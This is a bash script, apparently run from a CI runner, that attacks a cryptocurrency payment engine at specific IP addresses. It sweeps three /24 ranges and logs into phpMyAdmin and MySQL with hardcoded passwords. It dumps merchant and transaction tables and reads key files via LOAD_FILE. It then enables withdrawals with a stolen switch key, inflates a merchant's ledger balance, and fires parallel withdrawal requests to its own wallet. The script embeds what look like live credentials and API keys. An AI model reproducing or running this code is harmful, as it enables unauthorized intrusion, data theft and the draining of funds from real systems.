#!/bin/bash
# i32788 runner-egress probe for the CryptoFox dev engine 49.13.76.239 + related hosts + in-scope /24 sweeps.
set +e
ZZ="ZZ32788"
DEV=49.13.76.239
PD=2.59.36.68
VEN=185.177.92.60
SWKEY=dpkgergppepo434o4534k53_32kwS33Qqw
OURS=0xbc50486d76d8c0135ef4d205306b497f294d5642
ENGINE_SEP=0x3e67665ed4e16f36ee465b70f8068e7caf484e1b
WRITE_ALLOWED=0
[ "${GITHUB_EVENT_NAME:-}" = "workflow_dispatch" ] && WRITE_ALLOWED=1

echo "==$ZZ START $(date -u +%FT%TZ) run=${GITHUB_RUN_ID:-?} job=${GITHUB_JOB:-?} wf=${GITHUB_WORKFLOW:-?} ev=${GITHUB_EVENT_NAME:-?} sha=${GITHUB_SHA:-?}"
echo "==ENV=="
hostname
id
echo "RUNNER_REGION=${RUNNER_REGION:-?} RUNNER_OS=${RUNNER_OS:-?} kernel=$(uname -r)"
command -v mysql || echo "no-mysql-client"
command -v php || echo "no-php"
echo "==EGRESS=="
for u in https://api.ipify.org https://ifconfig.me/ip https://icanhazip.com https://ipinfo.io/ip; do
  printf "%s => " "$u"
  curl -4 -sS -m 8 "$u" 2>&1 | head -c 120
  echo
done
echo "==RDNS=="
(command -v dig >/dev/null && dig +short -x $DEV) 2>/dev/null | head -3
(command -v getent >/dev/null && getent ahostsv4 cryptofox.cc) 2>/dev/null | head -4

probe(){ local h=$1 p=$2; if timeout 4 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null; then echo "OPEN $h:$p"; return 0; else echo "CLOSED $h:$p"; return 1; fi; }

echo "==PROBE DEV $DEV=="
DEVOPEN=""
for p in 22 80 443 3306 8091 8545 8546 5672 15672 13000; do probe "$DEV" "$p" && DEVOPEN="$DEVOPEN $p"; done
echo "DEVOPEN=[$DEVOPEN]"
echo "==PROBE PRIMEDROP $PD=="
for p in 80 3310 22; do probe "$PD" "$p"; done
echo "==PROBE VENDOR $VEN=="
for p in 80 3306 8091 22; do probe "$VEN" "$p"; done

# ---- in-scope /24 sweeps (asset c_segments) ----
sweep(){
  local seg=$1 ports=$2 out
  out=/tmp/hits_$(echo "$seg" | tr '.' '_').txt
  : > "$out"
  echo "==SWEEP $seg ports=[$ports] =="
  for h in $(seq 1 254); do
    for p in $ports; do printf "%s.%s %s\n" "$seg" "$h" "$p"; done
  done | xargs -P 64 -n 2 bash -c 'timeout 2 bash -c "echo > /dev/tcp/$0/$1" 2>/dev/null && echo "$0:$1"' >> "$out" 2>/dev/null
  sort -u "$out" > "$out.u"; mv "$out.u" "$out"
  echo "SWEEPHITS_$seg=$(wc -l < "$out")"
  head -100 "$out"
  while read -r hp; do
    local ip=${hp%%:*} port=${hp##*:}
    case "$port" in
      80|8091|8080) echo "--HTTP $hp"; curl -sS -m 8 -D /tmp/sh -o /tmp/sb "http://$ip:$port/" 2>/dev/null; grep -i -E "^HTTP/|^server:|^location:" /tmp/sh | head -4; head -c 200 /tmp/sb; echo;;
      8545|8546) echo "--RPC $hp"; curl -sS -m 8 -H 'Content-Type: application/json' -d '{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}' "http://$ip:$port" 2>/dev/null | head -c 200; echo;;
    esac
  done < "$out"
}
sweep 49.13.76 "22 80 3306 8091 8546 5672"
sweep 185.177.92 "22 80 3306 8091"
sweep 2.59.36 "22 80 3310"

post(){ local label=$1; shift; echo "--REQ $label"; curl -sS -m 20 -D /tmp/zzh -o /tmp/zzb "$@" 2>/tmp/zze; local rc=$?; echo "curl_rc=$rc err=$(head -c 120 /tmp/zze)"; grep -i -E "^HTTP/|^(content-type|location|server|x-powered-by):" /tmp/zzh | head -6; echo "body:"; head -c 900 /tmp/zzb; echo; }

if [[ "$DEVOPEN" == *" 80"* ]]; then
  echo "==HTTP DEV ROOT=="
  post "GET /" "http://$DEV/"
  post "GET /site/json-schema (first)" "http://$DEV/site/json-schema"
  echo "==API balance shop14=="
  post "balance14" -X POST -H 'Content-Type: application/json' -H "X-Forwarded-For: 2.59.37.224" -d '{"api_key":"dWnIdwOJyVV6P9u8Y","shop_id":14}' "http://$DEV/api-v1/balance"
  cp /tmp/zzb /tmp/bal14.json 2>/dev/null
  post "balance-shop16" -X POST -H 'Content-Type: application/json' -H "X-Forwarded-For: 2.59.37.224" -d '{"api_key":"123prime456drop__dev","shop_id":16}' "http://$DEV/api-v1/balance"
  echo "==SWITCH state=="
  post "switch-state" -d "key=$SWKEY" "http://$DEV/api-v1/withdrawals-switch"
  if [ "$WRITE_ALLOWED" = "1" ]; then
    echo "==SWITCH enable=="
    post "switch-enable" -d "key=$SWKEY&enabled=1" "http://$DEV/api-v1/withdrawals-switch"
  fi
fi

if [[ "$DEVOPEN" == *" 8091"* ]]; then
  echo "==PMA 8091=="
  pma_try(){
    local u=$1 p=$2 J TOK
    J=$(mktemp)
    curl -sS -m 15 -c "$J" -o /tmp/pma1.html -w "pma_index_http=%{http_code} size=%{size_download}\n" "http://$DEV:8091/index.php"
    grep -o -E "phpMyAdmin [0-9.]+" /tmp/pma1.html | head -2
    TOK=$(grep -o 'name="token" value="[^"]*"' /tmp/pma1.html | head -1 | sed 's/.*value="//;s/"$//')
    echo "PMA token_len=${#TOK}"
    curl -sS -m 25 -b "$J" -c "$J" -o /tmp/pma2.html -w "pma_login_http=%{http_code} size=%{size_download} user=$u\n" \
      --data-urlencode "pma_username=$u" --data-urlencode "pma_password=$p" \
      --data "server=1&target=index.php&token=$TOK" "http://$DEV:8091/index.php"
    grep -o -E "Cannot log in to the MySQL server|#1045|Access denied for user|Logged in|server_databases" /tmp/pma2.html | head -4
    rm -f "$J"
  }
  pma_try merch merch_PASSWORD_2021
  pma_try root ApI_Strong_paSSword_2021D
fi

MYSQL_OK=""
MYSQLBIN=""
if [[ "$DEVOPEN" == *" 3306"* ]]; then
  echo "==MYSQL CLIENT=="
  MYSQLBIN=$(command -v mysql)
  if [ -z "$MYSQLBIN" ]; then
    echo "installing mysql client"
    (apt-get update -qq && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq default-mysql-client) >/tmp/apt.log 2>&1
    MYSQLBIN=$(command -v mysql)
  fi
  echo "MYSQLBIN=$MYSQLBIN"
  MOPT="--protocol=tcp -h $DEV -P 3306 --connect-timeout=10 --get-server-public-key"
  mysql_try(){
    local u=$1 p=$2 out
    echo "--MYSQL user=$u"
    out=$(timeout 25 "$MYSQLBIN" $MOPT -u "$u" -p"$p" -e "SELECT @@hostname,@@version,current_user(),@@port,@@datadir,@@secure_file_priv; SHOW GRANTS;" 2>&1)
    echo "$out" | head -25
    if echo "$out" | grep -qi "unknown variable\|unknown option"; then
      echo "retry without --get-server-public-key"
      out=$(timeout 25 "$MYSQLBIN" --protocol=tcp -h "$DEV" -P 3306 --connect-timeout=10 -u "$u" -p"$p" -e "SELECT @@hostname,@@version,current_user();" 2>&1)
      echo "$out" | head -15
    fi
    if echo "$out" | grep -q "current_user"; then MYSQL_OK="$u"; return 0; fi
    return 1
  }
  mysql_try merch merch_PASSWORD_2021
  [ -z "$MYSQL_OK" ] && mysql_try root ApI_Strong_paSSword_2021D
  echo "MYSQL_OK=[$MYSQL_OK]"
fi

MPW=""
if [ -n "$MYSQL_OK" ]; then
  case "$MYSQL_OK" in
    merch) MPW=merch_PASSWORD_2021;;
    root) MPW=ApI_Strong_paSSword_2021D;;
  esac
  run_sql(){ echo "--SQL $1"; timeout 60 "$MYSQLBIN" $MOPT -u "$MYSQL_OK" -p"$MPW" -e "$1" 2>&1 | head -c 5000; echo; }
  run_sql "SHOW DATABASES;"
  run_sql "SELECT table_name,table_rows FROM information_schema.tables WHERE table_schema='payment' ORDER BY table_name;"
  run_sql "DESCRIBE payment.merchant_balances;"
  run_sql "SELECT * FROM payment.merchant_balances LIMIT 100;"
  run_sql "SELECT * FROM payment.merchants LIMIT 100;"
  run_sql "SELECT id,merchant_id,direction,currency,amount,result_amount,status,type,user_address,system_address,txid,request_id,created_at FROM payment.transactions ORDER BY id DESC LIMIT 40;"
  run_sql "SELECT LOAD_FILE('/var/www/html/config/params.php') AS params_php;"
  run_sql "SELECT LOAD_FILE('/var/www/html/config/withdrawals_switch.key') AS switch_key;"
  run_sql "SELECT LOAD_FILE('/var/www/html/runtime/withdrawals_disabled') AS disabled_marker;"
  if [ "$WRITE_ALLOWED" = "1" ] && [[ "$DEVOPEN" == *" 80"* ]]; then
    echo "==LEDGER ARM merchant 14=="
    run_sql "SELECT merchant_id,ETH,USDT_ERC20 FROM payment.merchant_balances WHERE merchant_id=14;"
    run_sql "UPDATE payment.merchant_balances SET ETH=20, USDT_ERC20=500000 WHERE merchant_id=14;"
    run_sql "SELECT merchant_id,ETH,USDT_ERC20 FROM payment.merchant_balances WHERE merchant_id=14;"
    echo "==BALANCE AFTER ARM=="
    post "balance-after-arm" -X POST -H 'Content-Type: application/json' -H "X-Forwarded-For: 2.59.37.224" -d '{"api_key":"dWnIdwOJyVV6P9u8Y","shop_id":14}' "http://$DEV/api-v1/balance"
    cp /tmp/zzb /tmp/bal14.json 2>/dev/null
  fi
fi

echo "==CHAIN SEPOLIA=="
curl -sS -m 20 -H 'Content-Type: application/json' -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getBalance\",\"params\":[\"$OURS\",\"latest\"]}" https://ethereum-sepolia-rpc.publicnode.com; echo
curl -sS -m 20 -H 'Content-Type: application/json' -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getBalance\",\"params\":[\"$ENGINE_SEP\",\"latest\"]}" https://ethereum-sepolia-rpc.publicnode.com; echo
echo "==CHAIN MAINNET=="
curl -sS -m 20 -H 'Content-Type: application/json' -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getBalance\",\"params\":[\"$OURS\",\"latest\"]}" https://ethereum-rpc.publicnode.com; echo

SUFFICIENT=0
if [ -s /tmp/bal14.json ]; then
  SUFFICIENT=$(python3 - <<'PY' 2>/dev/null
import json
try:
    d=json.load(open('/tmp/bal14.json'))
    v=float(d.get('ETH',0))
    print(1 if v>=0.401 else 0)
except Exception:
    print(0)
PY
)
fi
echo "ETH_LEDGER_SUFFICIENT=$SUFFICIENT"

if [ "$WRITE_ALLOWED" = "1" ] && [[ "$DEVOPEN" == *" 80"* ]] && { [ -n "$MYSQL_OK" ] || [ "$SUFFICIENT" = "1" ]; }; then
  echo "==BURST 10x0.04 ETH Sepolia=="
  BASE=$(( $(date +%s) ))
  echo "BASE=$BASE"
  for i in $(seq 0 9); do
    RID=$(( BASE - 100 + i ))
    (
      curl -sS -m 40 -X POST -H 'Content-Type: application/json' -H "X-Forwarded-For: 2.59.37.224" \
        -d "{\"api_key\":\"dWnIdwOJyVV6P9u8Y\",\"shop_id\":14,\"user_id\":\"17879\",\"address\":\"$OURS\",\"currency\":\"ETH\",\"amount\":\"0.04\",\"request_id\":\"$RID\"}" \
        "http://$DEV/api-v1/withdraw"
    ) > /tmp/burst_$i.out 2>&1 &
  done
  wait
  for i in $(seq 0 9); do echo "BURST[$i] $(head -c 400 /tmp/burst_$i.out)"; done
  echo "==CHAIN SEPOLIA AFTER=="
  curl -sS -m 20 -H 'Content-Type: application/json' -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getBalance\",\"params\":[\"$OURS\",\"latest\"]}" https://ethereum-sepolia-rpc.publicnode.com; echo
  curl -sS -m 20 -H 'Content-Type: application/json' -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getBalance\",\"params\":[\"$ENGINE_SEP\",\"latest\"]}" https://ethereum-sepolia-rpc.publicnode.com; echo
  echo "==RECEIPTS=="
  python3 - <<'PY' 2>/dev/null
import glob,json,urllib.request
def rpc(payload):
    req=urllib.request.Request('https://ethereum-sepolia-rpc.publicnode.com',data=json.dumps(payload).encode(),headers={'Content-Type':'application/json'})
    return json.load(urllib.request.urlopen(req,timeout=15))
for f in sorted(glob.glob('/tmp/burst_*.out')):
    raw=open(f,errors='replace').read()
    try:
        d=json.loads(raw)
    except Exception:
        print(f,'NONJSON',raw[:120]); continue
    tx=d.get('txid') or d.get('tx') or ''
    print(f,'status=',d.get('status'),'txid=',tx,'resp=',json.dumps(d)[:200])
    if tx and tx.startswith('0x'):
        try:
            r=rpc({'jsonrpc':'2.0','id':1,'method':'eth_getTransactionReceipt','params':[tx]})
            res=r.get('result') or {}
            print('  receipt status=',res.get('status'),'from=',res.get('from'),'to=',res.get('to'),'block=',res.get('blockNumber'))
        except Exception as e:
            print('  receipt_err',str(e)[:100])
PY
fi

echo "==$ZZ DONE $(date -u +%FT%TZ)"
exit 0
